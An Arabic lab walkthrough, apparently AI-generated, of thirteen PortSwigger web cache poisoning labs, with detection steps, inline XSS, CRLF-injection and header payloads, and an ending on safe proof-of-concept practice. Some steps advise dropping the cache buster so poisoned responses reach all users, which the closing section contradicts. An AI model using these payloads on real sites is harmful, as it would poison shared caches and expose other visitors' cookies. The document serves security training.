سأقدم لك ملاحظة شاملة تغطي **مختبرات Web Cache Poisoning الثلاثة عشر** في PortSwigger. سأركز على **كيف تفكر في كل حالة**، وكيف تكتشفها، وما الذي ترسله، وما الذي تبحث عنه في الاستجابة، مع الحمولة النموذجية. الهدف هو أن تتمكن من مراجعة الحالات بسرعة، وفهم المنطق وراء كل حل، وليس حفظ الحلول فقط.

---

## 🧠 الجزء المفاهيمي: ما يجب أن تفهمه قبل أي مختبر

**Web Cache Poisoning** يحدث عندما:
1.  **مدخل يتحكم فيه المهاجم** (Header، Cookie، Query Parameter، Body) يؤثر على محتوى الاستجابة.
2.  **هذا المدخل غير ممثل في Cache Key** (أي أن الـ Cache لا يعتبره جزءًا من هوية الطلب).
3.  **الـ Cache يخزن الاستجابة الملوثة** ويقدمها لمستخدمين آخرين يطلبون نفس المفتاح (Cache Key).

**السؤال المحوري**: "هل هناك فرق بين ما يستخدمه الخادم لإنتاج الاستجابة، وما يستخدمه الـ Cache لتحديد هوية الطلب؟"

**أدوات مساعدة**:
- **Param Miner** (إضافة Burp) لاكتشاف الـ Headers والـ Parameters المخفية.
- **Cache Buster**: إضافة معامل عشوائي (مثل `?cb=123`) لكل طلب لضمان الحصول على استجابة جديدة من الخادم الأصلي (تجاوز الـ Cache مؤقتًا أثناء الاختبار).

---

## 🗺️ خريطة المختبرات الثلاثة عشر

| # | اسم المختبر (PortSwigger) | جوهر الخلل | نوع المدخل غير المحسوب |
| :--- | :--- | :--- | :--- |
| **1** | Web cache poisoning with an unkeyed header | Header يؤثر على الاستجابة ولا يدخل في Cache Key | `X-Forwarded-Host` |
| **2** | Web cache poisoning with an unkeyed cookie | Cookie يؤثر على الاستجابة ولا يدخل في Cache Key | `fehost` |
| **3** | Web cache poisoning with multiple headers | يتطلب Headerين معًا لتحقيق التأثير | `X-Forwarded-Scheme` + `X-Forwarded-Host` |
| **4** | Targeted web cache poisoning using an unknown header | Header مخفي + `Vary: User-Agent` | `X-Host` (يحتاج `User-Agent` الضحية) |
| **5** | Web cache poisoning via an unkeyed query string | كل الـ Query String غير محسوب | `?anything` |
| **6** | Web cache poisoning via an unkeyed query parameter | معامل محدد فقط غير محسوب | `utm_content` (مثلاً) |
| **7** | Parameter cloaking | اختلاف تفسير الفواصل بين الخادم والـ Cache | `?callback=setCountryCookie&utm_content=...` |
| **8** | Web cache poisoning via a fat GET request | GET Body يؤثر على الاستجابة ولا يدخل في Cache Key | `callback` في الـ Body |
| **9** | Web cache poisoning via ambiguous requests (أو URL normalization) | طلبات غامضة/تطبيع مختلف للمسار | `Host` مزدوج أو `..%2f` |
| **10** | Cache key injection | التلاعب بمكونات Cache Key + حقن Headers (CRLF) | `Origin` + `cors=1` |
| **11** | Internal cache poisoning | طبقات Cache متعددة بمفاتيح مختلفة | `X-Forwarded-Host` + موارد داخلية |
| **12** | Combining web cache poisoning vulnerabilities | سلسلة استغلال (عدة ثغرات معًا) | متعدد |
| **13** | Exploiting HTTP request smuggling to perform web cache poisoning (أو HTTP/2 request tunnelling) | Request Smuggling + Cache Poisoning | `Content-Length` / `Transfer-Encoding` |

> **ملاحظة**: بعض القوائم قد تدمج أو تفصل مختبرات مثل "URL normalization" و"ambiguous requests". المبدأ واحد: اختلاف تفسير الطلب بين طبقة وأخرى.

---

## 🔍 شرح كل حالة: ماذا تفعل بالضبط

### 1️⃣ Unkeyed Header (`X-Forwarded-Host`)

- **كيف تكتشف**: استخدم Param Miner. أو جرّب يدويًا `X-Forwarded-Host: your-exploit-server.com` وراقب إذا تغير رابط JavaScript في الاستجابة (مثل `tracking.js`).
- **ماذا ترسل**: `GET /?cb=123` مع `X-Forwarded-Host: exploit-server.com`.
- **ما تبحث عنه**: أن الرابط في الاستجابة أصبح يشير إلى خادمك، وأن `X-Cache: hit` بعد إعادة الطلب بدون الهيدر (مع نفس `cb`).
- **الحمولة النهائية**: ضع في Exploit Server ملفًا في المسار `/resources/js/tracking.js` يحتوي `alert(document.cookie)`. ثم أرسل الطلب المسموم عدة مرات حتى يخزن الـ Cache استجابة تشير إلى خادمك. أزل الـ Cache Buster وأعد الطلب حتى يصيب الـ Cache لجميع المستخدمين.

### 2️⃣ Unkeyed Cookie (`fehost`)

- **كيف تكتشف**: افحص الكوكيز في الصفحة. إذا رأيت كوكي مثل `fehost=somevalue` ينعكس في HTML، جرّب تغييره إلى قيمة تحتوي على حمولة.
- **ماذا ترسل**: `Cookie: fehost="><script>alert(1)</script>` (أو كسر السياق المناسب).
- **ما تبحث عنه**: انعكاس القيمة في الاستجابة. ثم أرسل الطلب مع `?cb=123` (لضمان عدم وجود استجابة مخزنة)، وتأكد من أن الاستجابة المسمومة تُخزن.
- **الحمولة**: `fehost="><script>alert(1)</script>` أو `fehost=</script><script>alert(1)</script>` حسب السياق.

### 3️⃣ Multiple Headers (`X-Forwarded-Scheme` + `X-Forwarded-Host`)

- **كيف تكتشف**: استخدم Param Miner لاكتشاف `X-Forwarded-Scheme`. لاحظ أن القيمة `https` تعيد 200، وأي قيمة أخرى تعيد 302 (إعادة توجيه) إلى قيمة `X-Forwarded-Host`.
- **ماذا ترسل**: `GET /?cb=123` مع `X-Forwarded-Scheme: http` (أو أي قيمة غير `https`) و`X-Forwarded-Host: exploit-server.com`.
- **ما تبحث عنه**: استجابة 302 مع `Location: https://exploit-server.com/...` يتم تخزينها. بعد إزالة الهيدرين (مع نفس `cb`)، يجب أن تحصل على نفس إعادة التوجيه من الـ Cache.
- **الحمولة**: اجعل `X-Forwarded-Host` يشير إلى خادمك، والمسار في `Location` يشير إلى `/resources/js/tracking.js` الموجود على خادمك (الذي يحتوي `alert(document.cookie)`).

### 4️⃣ Unknown Header + `Vary: User-Agent` (`X-Host`)

- **كيف تكتشف**: Param Miner يكتشف `X-Host`. لاحظ أن الاستجابة تحتوي على `Vary: User-Agent`، مما يعني أن الـ Cache يخزن نسخة منفصلة لكل `User-Agent`.
- **ماذا ترسل**: تحتاج إلى **`User-Agent` الضحية** بالضبط. احصل عليه عن طريق حقن `<img src="https://exploit-server.com/log">` في تعليق (حيث يُسمح بـ HTML)، ثم افحص سجلات Exploit Server لترى `User-Agent` الخاص بالضحية.
- **ما تبحث عنه**: بعد معرفة `User-Agent`، أرسل طلبًا مسمومًا بـ `X-Host: exploit-server.com` و **نفس `User-Agent`**، مع `?cb=123`. ثم أزل `X-Host` وأعد الطلب بنفس `User-Agent` و `cb` للتأكد من `X-Cache: hit`.
- **الحمولة**: اجعل `X-Host` يشير إلى خادمك، وضع في Exploit Server استجابة (أو ملف JS) تحتوي `alert(document.cookie)`.

### 5️⃣ Unkeyed Query String

- **كيف تكتشف**: أضف أي معامل عشوائي إلى الرابط (مثل `?test=1`). لاحظ أن الاستجابة تتغير (ربما تحتوي على رابط انعكاس أو رسالة خطأ). ثم أضف `?test=2` واستخدم `Pragma: x-get-cache-key` (أو أداة مشابهة) لترى أن الـ Cache Key لا يتضمن الـ Query String.
- **ماذا ترسل**: `GET /?evil=<script>alert(1)</script>` (حسب سياق الانعكاس). استخدم `cb` عشوائي أولاً لضمان استجابة جديدة.
- **ما تبحث عنه**: انعكاس الحمولة في الاستجابة. ثم أرسل الطلب عدة مرات حتى `X-Cache: hit`، وأزل `cb` وأعد الطلب للتأكد من أن الـ Cache يخدم الحمولة لجميع المستخدمين.
- **الحمولة**: استخدم `?<script>alert(1)</script>` أو ما يناسب السياق.

### 6️⃣ Unkeyed Query Parameter

- **كيف تكتشف**: جرّب معاملات شائعة مثل `utm_content`، `utm_source`، `fbclid`. راقب إذا كان أحدها ينعكس في الاستجابة دون أن يدخل في Cache Key.
- **ماذا ترسل**: `GET /?utm_content=<script>alert(1)</script>&cb=123`.
- **ما تبحث عنه**: انعكاس الحمولة. ثم تأكد من التخزين (`X-Cache: hit`) بعد إزالة `cb`.
- **الحمولة**: `<script>alert(1)</script>` في قيمة المعامل الذي ينعكس.

### 7️⃣ Parameter Cloaking

- **كيف تكتشف**: لاحظ أن التطبيق يستخدم معاملًا مثل `callback` لتعيين اسم دالة JSONP. جرّب إضافة `?callback=setCountryCookie&utm_content=...`. الفكرة هي أن الـ Cache قد يعتبر `callback` هو المفتاح، بينما الخادم يقرأ `utm_content` (أو العكس).
- **ماذا ترسل**: استخدم فاصلًا مثل `;` أو `&` لجعل الخادم يفسر المعاملات بشكل مختلف عن الـ Cache. مثال: `GET /?callback=setCountryCookie&utm_content=evil` حيث `evil` هو اسم دالة ضارة.
- **ما تبحث عنه**: أن الاستجابة تحتوي على `evil(...)` بينما `X-Cache: hit` يظهر أن الـ Cache خزن الاستجابة تحت مفتاح `callback=setCountryCookie`.
- **الحمولة**: استبدل اسم الدالة في الاستجابة بدالة يتم تعريفها في الصفحة (أو استخدم `alert(1)`).

### 8️⃣ Fat GET Request

- **كيف تكتشف**: أرسل طلب `GET` مع `Content-Type: application/x-www-form-urlencoded` و Body يحتوي على `callback=evil`. لاحظ أن الخادم يستخدم قيمة `callback` من الـ Body، بينما الـ Cache Key يعتمد فقط على URL (الذي يحتوي على `callback=setCountryCookie`).
- **ماذا ترسل**: `GET /js/geolocate.js?callback=setCountryCookie` مع Body: `callback=alert(1)`.
- **ما تبحث عنه**: الاستجابة تحتوي على `alert(1)(...)` بدلاً من `setCountryCookie(...)`. ثم أرسل طلبًا عاديًا بدون Body وتأكد من أن `X-Cache: hit` يخدم الاستجابة المسمومة.
- **الحمولة**: `callback=alert(1)` في Body.

### 9️⃣ Ambiguous Requests / URL Normalization

- **كيف تكتشف**: أرسل طلبًا يحتوي على **`Host` header مزدوج** (أو مسار غامض مثل `..%2f`). لاحظ أن الخادم الأمامي يتحقق من `Host` الأول، بينما الخادم الخلفي يستخدم الثاني (أو يطبع المسار). قد ينعكس `Host` الثاني في رابط JavaScript.
- **ماذا ترسل**: `GET /?cb=123` مع `Host: lab-id` و `Host: exploit-server.com`.
- **ما تبحث عنه**: أن الاستجابة تحتوي على رابط يشير إلى `exploit-server.com`، وأن `X-Cache: hit` يظهر بعد إزالة `Host` الثاني (مع نفس `cb`).
- **الحمولة**: ضع في Exploit Server ملف JS بالمسار المطلوب يحتوي `alert(document.cookie)`.

### 🔟 Cache Key Injection (Expert)

- **كيف تكتشف**: ابحث عن نقاط نهاية تستخدم `cors=1` (أو ما شابه) وتعالج `Origin`. جرّب حقن CRLF (`%0d%0a`) في `Origin` لإضافة Headers إلى الاستجابة (مثل `Content-Length`).
- **ماذا ترسل**: `GET /js/localize.js?cors=1` مع `Origin: exploit-server.com%0d%0aContent-Length:%208%0d%0a%0d%0aalert(1)`. قد تحتاج إلى تنسيق دقيق.
- **ما تبحث عنه**: أن الاستجابة تحتوي على `alert(1)` في Body، وأن `X-Cache: hit` يخزن هذه الاستجابة تحت مفتاح `cors=1`. ثم استخدم `utm_content` لتوجيه الضحية إلى `/login?lang=en` حيث يتم تحميل `localize.js` المسموم.
- **الحمولة**: سلسلة معقدة تتضمن حقن `Content-Length` و Body يحتوي `alert(1)`. راجع ملاحظتك السابقة للتفاصيل【ملاحظة المستخدم】.

### 1️⃣1️⃣ Internal Cache Poisoning

- **كيف تكتشف**: لاحظ أن الصفحة تحتوي على موارد متعددة (`canonical`، `analytics.js`، `geolocate.js`). أضف `X-Forwarded-Host: exploit-server.com` ولاحظ أي الروابط تغير. ثم أزل الهيدر وأعد الطلب: قد يظل بعض الروابط (مثل `geolocate.js`) يشير إلى خادمك بينما تعود روابط أخرى للمضيف الأصلي. هذا يعني أن هناك طبقة Cache داخلية تخزن هذا المورد بشكل منفصل.
- **ماذا ترسل**: استخدم `?cb=12345` مع `X-Forwarded-Host: exploit-server.com`. ثم أزل الهيدر وأعد الطلب بنفس `cb` لترى أي الموارد بقيت مسمومة.
- **ما تبحث عنه**: أن `geolocate.js` (أو مورد داخلي آخر) لا يزال يشير إلى خادمك بعد إزالة الهيدر. ضع في Exploit Server ملفًا بهذا الاسم يحتوي `alert(document.cookie)`.
- **الحمولة**: `alert(document.cookie)` في `/js/geolocate.js` على خادمك【ملاحظة المستخدم】.

### 1️⃣2️⃣ Combining Vulnerabilities

- **كيف تكتشف**: قد تحتاج إلى الجمع بين عدة أجزاء: Header غير محسوب + Cookie غير محسوبة + Query Parameter غير محسوب. راقب أي مدخل يؤثر على الاستجابة ولا يدخل في Cache Key.
- **ماذا ترسل**: استخدم سلسلة من الطلبات المسمومة (مثلاً Header يغير رابط JS، وCookie يغير قيمة أخرى). الهدف هو تخزين استجابة تحتوي على الحمولة الكاملة.
- **ما تبحث عنه**: أن الاستجابة المخزنة تحتوي على `alert(document.cookie)` أو حمولة أخرى، وأن الضحية عندما يزور الصفحة يتم تنفيذها.
- **الحمولة**: تعتمد على التركيبة. راجع الحلول الرسمية لكل مختبر من هذا النوع.

### 1️⃣3️⃣ Request Smuggling → Cache Poisoning (أو HTTP/2 Tunnelling)

- **كيف تكتشف**: ابحث عن اختلاف في معالجة `Content-Length` و`Transfer-Encoding` بين الخادم الأمامي والخلفي. أو استخدم HTTP/2 downgrade (تحويل HTTP/2 إلى HTTP/1.1) مع Headers غير منقاة.
- **ماذا ترسل**: طلب مهرب (Smuggled) يحتوي على طلب ثانٍ مخفي، حيث الطلب الثاني يملأ الـ Cache باستجابة ضارة.
- **ما تبحث عنه**: أن الـ Cache يخزن استجابة للطلب الثاني (الذي لم يكن مقصودًا) ويقدمها للمستخدمين.
- **الحمولة**: استخدم تقنيات Request Smuggling (CL.TE أو TE.CL) لتسميم الـ Cache. راجع مختبرات HTTP Request Smuggling للحصول على الحمولات الأساسية.

---

## ✅ قائمة تحقق سريعة (Checklist)

- [ ] هل المورد قابل للتخزين المؤقت؟ (`Cache-Control`, `Age`, `X-Cache`)
- [ ] هل جربت Headers شائعة (`X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Host`)؟
- [ ] هل جربت Cookies؟
- [ ] هل جربت Query Parameters (`utm_*`, `callback`, `cors`)?
- [ ] هل جربت Fat GET (Body في GET)؟
- [ ] هل جربت طلبات غامضة (Host مزدوج، مسارات غريبة)؟
- [ ] هل اكتشفت `Vary` (مثل `User-Agent`) وتأكدت من الحاجة إلى محاكاة الضحية؟
- [ ] هل توجد طبقات Cache متعددة (موارد داخلية)؟
- [ ] هل يمكنك إثبات أن طلبًا عاديًا لاحقًا يحصل على الاستجابة الملوثة؟
- [ ] هل يمكن أن يؤثر ذلك على مستخدم آخر (XSS، Redirect، تسريب)؟

---

## 💡 خلاصة: كيف تفكر في Bug Bounty الحقيقي

1. **لا تبدأ بالحمولة**، بل بفهم سلوك الـ Cache. أرسل طلبًا عاديًا، سجل الـ Headers، أضف `?cb=123`، أرسل مرة أخرى، راقب `X-Cache`.
2. **استخدم Param Miner** لاكتشاف المدخلات المخفية (Headers، Parameters).
3. **افترض أن أي مدخل يؤثر على الاستجابة قد يكون غير محسوب**، وجرّبه واحدًا تلو الآخر.
4. **تحقق دائمًا من التخزين**: أعد الطلب بدون المدخل المسموم (مع نفس الـ Cache Buster) للتأكد من أن الـ Cache يخدم الاستجابة الملوثة.
5. **أثبت الأثر**: لا تكتفِ بـ `X-Cache: hit`، بل أثبت أن الضحية (أو متصفح آخر) يتلقى الاستجابة الضارة وينفذها.

بهذه الملاحظة، يمكنك مراجعة أي مختبر من مختبرات Web Cache Poisoning بسرعة، وفهم **لماذا** يعمل كل حل، وليس فقط **ماذا** تفعل.

---

## ✅ حد التوقف وإثبات الضرر للتقرير (Safe PoC & When to Stop)

* **متى تتوقف فوراً (Stop Condition):**
  * استخدم **دائماً** معامل كاش مخصص (Cache Buster) مثل `?cb=test123` حتى **لا تؤثر إطلاقاً** على الزوار الحقيقيين أو الكاش العام.
  * توقف فور إثبات انعكاس المدخل غير المفتاحي (Unkeyed input) وتخزينه في استجابة الكاش الخاصة بمسارك الاختباري فقط.
* **أقل دليل مطلوب لقبول التقرير (Minimal Proof for Triage):**
  * طلبان (الطلب الأول الذي وضع الأثر، والطلب الثاني النظيف مع نفس الـ Cache Buster الذي تلقى النسخة المخزنة) مع ترويسات `X-Cache` / `Age`.
  * توضيح أن الأثر كان معزولاً باستخدام Cache Buster.
* **ملاحظة لإغلاق التقرير (Impact & Fix):**
  * اقترح تضمين المدخلات المؤثرة في مفتاح الكاش أو تجاهل الترويسات غير الضرورية، وتعطيل الكاش للصفحات المعتمدة على مدخلات حساسة.
